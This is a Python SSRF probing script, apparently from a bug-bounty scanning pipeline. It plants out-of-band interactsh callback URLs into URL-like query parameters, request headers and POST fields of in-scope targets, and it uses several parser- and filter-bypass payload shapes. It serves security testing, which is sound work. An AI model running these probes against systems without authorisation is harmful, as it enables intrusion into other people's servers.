#!/usr/bin/env python3
"""SSRF probe lane — plants interactsh URLs in URL-shaped params + body fields.

Unlike reflected-XSS which fires on a visible echo, SSRF fires on an OUTBOUND
request from the target's backend. Detection relies entirely on the OOB
collaborator: payload reaches the server → server fetches it → interactsh
logs the DNS/HTTP hit → poller correlates the cid back to the plant and emits
a Finding. Encoded/filtered responses don't matter — only a real server-side
fetch triggers.

Requires the OOB poller to be running (it populates /opt/watch/logs/oob/pool.txt
with pre-registered interactsh URLs this lane pops from).

Each probe plants multiple payload shapes per param so a WAF or URL-parser
gotcha doesn't blind us:
  * bare  : http://<cid>.oob../                    — vanilla
  * noscheme : //<cid>.oob../                       — schema-relative
  * userinfo : http://<cid>.oob..@legit/            — userinfo tricks SSRF
                                                      regexes that stop at "@"
  * backslash : http:/\\<cid>.oob../                — some Go/JS URL parsers
                                                      split on backslash
  * at-path  : https://legit/@<cid>.oob../          — route-through tricks
                                                      used against curl-ish
                                                      backends

Also probes common BODY fields on POST (webhook, callback_url, image_url) and
headers routinely used to drive back-end fetches (X-Forwarded-Host, Referer,
Forwarded).

  python3 scripts/ssrf_probe_run.py --max-minutes 15
"""
import argparse
import json
import os
import re
import sys
import time
from datetime import datetime, timedelta
from urllib.parse import urlencode, urlsplit, urlunsplit

sys.path.insert(0, "/opt/watch")

import requests  # noqa: E402
import urllib3  # noqa: E402

urllib3.disable_warnings()

from mongoengine import Document  # noqa: E402
from mongoengine.fields import DateTimeField, StringField  # noqa: E402

from database.db import Urls  # noqa: E402
from utils.recon import (  # noqa: E402
    Deadline, env_int, host_of, in_scope, log, scope_index,
)

UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36")
POOL_PATH = "/opt/watch/logs/oob/pool.txt"

# Params whose VALUE is likely to be treated as a URL by the backend.
SSRF_PARAM_NAMES = frozenset({
    "url", "uri", "link", "href", "src", "source", "path", "file", "filename",
    "redirect", "redirect_url", "redirect_uri", "return", "return_to",
    "return_url", "returnurl", "next", "next_url", "continue", "goto",
    "destination", "dest", "callback", "callback_url", "webhook",
    "webhook_url", "notify_url", "notify", "target", "endpoint", "site",
    "host", "domain", "image", "img", "img_url", "image_url", "avatar",
    "avatar_url", "logo", "logo_url", "thumbnail", "fetch", "load", "proxy",
    "proxy_url", "import", "feed", "feed_url", "rss", "resource", "share",
    "share_url", "preview", "preview_url", "iframe", "u", "r",
})
# Header names that are commonly used by back-ends to decide where to fetch next.
HEADER_FIELDS = ("X-Forwarded-Host", "X-Forwarded-For", "X-Original-URL",
                 "X-Rewrite-URL", "Forwarded", "Referer", "Origin",
                 "X-Client-IP", "True-Client-IP")
# POST fields common on ticketing / avatar / share / webhook endpoints.
POST_FIELDS = ("url", "callback_url", "webhook_url", "image_url", "avatar_url",
               "redirect_uri", "site", "link")


class SsrfProbe(Document):
    """One planted SSRF probe. `cid` is the interactsh correlation id the
    callback will carry; poller joins on it."""
    program_name = StringField(required=True)
    cid = StringField(required=True, unique=True)
    target = StringField(required=True)
    host = StringField()
    where = StringField()            # "query:url", "header:Referer", "post:webhook_url"
    variant = StringField()          # "bare", "noscheme", "userinfo", "backslash", "at-path"
    method = StringField()
    status_code = StringField(default="")
    planted_at = DateTimeField(default=datetime.now)

    meta = {
        "collection": "ssrf_probes",
        "indexes": [
            {"fields": ["cid"], "unique": True},
            {"fields": ["program_name", "-planted_at"]},
            {"fields": ["target"]},
        ],
    }


def _pop_url():
    try:
        with open(POOL_PATH) as fh:
            urls = [ln.strip() for ln in fh if ln.strip()]
    except OSError:
        return None, None
    if not urls:
        return None, None
    first = urls[0]
    try:
        with open(POOL_PATH + ".tmp", "w") as fh:
            for u in urls[1:]:
                fh.write(u + "\n")
        os.replace(POOL_PATH + ".tmp", POOL_PATH)
    except Exception:
        pass
    cid = first.split(".", 1)[0]
    return cid, first


def _payloads(subdomain):
    """Return a list of (variant, payload) covering common SSRF-parser bypasses.
    All variants embed the SAME subdomain so ONE callback proves SSRF regardless
    of which parser path succeeded."""
    s = f"{subdomain}:8443"
    return [
        ("bare",      f"http://{s}/x"),
        ("noscheme",  f"//{s}/x"),
        ("userinfo",  f"http://{s}@example.com/x"),
        ("backslash", f"http:/\\{s}/x"),
        ("at-path",   f"https://example.com/@{s}/x"),
    ]


def _record(program, cid, target, host, where, variant, method, status):
    try:
        SsrfProbe(program_name=program, cid=cid, target=target, host=host,
                  where=where, variant=variant, method=method,
                  status_code=str(status) if status else "").save()
    except Exception:
        pass


def _candidates(index, limit, replant_cutoff, deadline):
    """In-scope URLs that have at least one SSRF-prone param and haven't been
    probed recently. Deduped per (program, host+path, param-set)."""
    recently = {p.target for p in SsrfProbe.objects(planted_at__gte=replant_cutoff).only("target")}
    seen, out = set(), []
    # Server-side filter: only rows whose params list intersects SSRF_PARAM_NAMES.
    q = {"params__in": list(SSRF_PARAM_NAMES)}
    rows = (Urls.objects(**q).only("program_name", "url", "path", "params", "subdomain")
            .no_cache().batch_size(128))
    try:
        for row in rows:
            if deadline.expired() or len(out) >= limit:
                break
            ssrf_params = sorted({p for p in (row.params or []) if p.lower() in SSRF_PARAM_NAMES})
            if not ssrf_params:
                continue
            url = row.url or ""
            host = host_of(url) or (row.subdomain or "")
            if not host:
                continue
            scopes, oos = index.get(row.program_name, ([], []))
            if not in_scope(host, scopes, oos):
                continue
            sp = urlsplit(url if "://" in url else f"https://{host}{row.path or '/'}")
            base = urlunsplit((sp.scheme or "https", sp.netloc, sp.path or "/", "", ""))
            key = (row.program_name, (sp.netloc + sp.path).lower(), tuple(ssrf_params))
            if key in seen or base in recently:
                continue
            seen.add(key)
            out.append((row.program_name, base, ssrf_params, host))
    finally:
        if rows._cursor_obj is not None:
            rows._cursor_obj.close()
    return out


def _probe_get_query(sess, program, base, params, host, rate, timeout):
    """One param, one variant, one cid. A callback stamps BOTH where (param
    name) and variant (parser bypass that succeeded) into the Finding."""
    sent = 0
    for p in params[:4]:
        for variant, pl_template in _payloads("placeholder"):
            cid, sub = _pop_url()
            if not cid:
                return sent
            payload = pl_template.replace("placeholder", sub)
            qs = urlencode({p: payload})
            url = f"{base}?{qs}"
            try:
                r = sess.get(url, timeout=timeout, allow_redirects=False, verify=False)
                status = r.status_code
            except Exception:
                status = None
            _record(program, cid, url, host, f"query:{p}", variant, "GET", status)
            sent += 1
            time.sleep(rate)
    return sent


def _probe_headers(sess, program, base, host, rate, timeout):
    """Send a single GET with SSRF-targeting headers, one cid per header so
    the Finding pinpoints which header drove the fetch."""
    sent = 0
    for h in HEADER_FIELDS:
        cid, sub = _pop_url()
        if not cid:
            return sent
        # For headers like X-Forwarded-Host / Host, server-side rewrites
        # usually expect just the host:port, not the full URL. Use bare host.
        payload = f"{sub}:8443" if "Host" in h else f"http://{sub}:8443/x"
        headers = {h: payload, "User-Agent": UA}
        try:
            r = sess.get(base, headers=headers, timeout=timeout,
                         allow_redirects=False, verify=False)
            status = r.status_code
        except Exception:
            status = None
        _record(program, cid, base, host, f"header:{h}", "bare", "GET", status)
        sent += 1
        time.sleep(rate)
    return sent


def _probe_post(sess, program, base, host, rate, timeout):
    """POST with each SSRF body field under its own cid."""
    sent = 0
    for f in POST_FIELDS:
        cid, sub = _pop_url()
        if not cid:
            return sent
        payload = f"http://{sub}:8443/x"
        try:
            r = sess.post(base, data={f: payload}, timeout=timeout,
                          allow_redirects=False, verify=False)
            status = r.status_code
        except Exception:
            status = None
        _record(program, cid, base, host, f"post:{f}", "bare", "POST", status)
        sent += 1
        time.sleep(rate)
    return sent


def run(max_minutes, max_urls, rate, timeout, replant_days):
    if not os.path.exists(POOL_PATH):
        print(json.dumps({"error": f"pool not found at {POOL_PATH} — start oob_poll_run.py first"}))
        return
    deadline = Deadline(max_minutes)
    index = scope_index()
    cutoff = datetime.now() - timedelta(days=replant_days)
    cands = _candidates(index, max_urls, cutoff, deadline)
    log(f"--- SSRF probe: {len(cands)} candidate(s)")
    totals = {"candidates": len(cands), "probes": 0, "get_query": 0,
              "headers": 0, "post": 0, "pool_exhausted": False}
    sess = requests.Session()
    sess.headers.update({"Accept": "*/*"})
    for program, base, params, host in cands:
        if deadline.expired():
            break
        try:
            n = _probe_get_query(sess, program, base, params, host, rate, timeout)
            totals["get_query"] += n; totals["probes"] += n
            if n == 0:
                totals["pool_exhausted"] = True; break
        except Exception:
            pass
        if deadline.expired():
            break
        try:
            n = _probe_headers(sess, program, base, host, rate, timeout)
            totals["headers"] += n; totals["probes"] += n
            if n == 0:
                totals["pool_exhausted"] = True; break
        except Exception:
            pass
        if deadline.expired():
            break
        try:
            n = _probe_post(sess, program, base, host, rate, timeout)
            totals["post"] += n; totals["probes"] += n
            if n == 0:
                totals["pool_exhausted"] = True; break
        except Exception:
            pass
    log(f"=== SSRF probe: {totals['probes']} probes across {totals['candidates']} "
        f"candidates (pool_exhausted={totals['pool_exhausted']}) ===")
    return totals


def main():
    ap = argparse.ArgumentParser(description="SSRF probe lane (OOB-based)")
    ap.add_argument("--max-minutes", type=float, default=None)
    ap.add_argument("--max-urls", type=int, default=env_int("SSRF_MAX_URLS", 40))
    ap.add_argument("--rate", type=float, default=float(os.getenv("SSRF_RATE", "0.3")))
    ap.add_argument("--timeout", type=int, default=env_int("SSRF_TIMEOUT", 10))
    ap.add_argument("--replant-days", type=int, default=env_int("SSRF_REPLANT_D", 14))
    args = ap.parse_args()
    out = run(args.max_minutes, args.max_urls, args.rate, args.timeout, args.replant_days)
    print(json.dumps(out or {}))


if __name__ == "__main__":
    main()
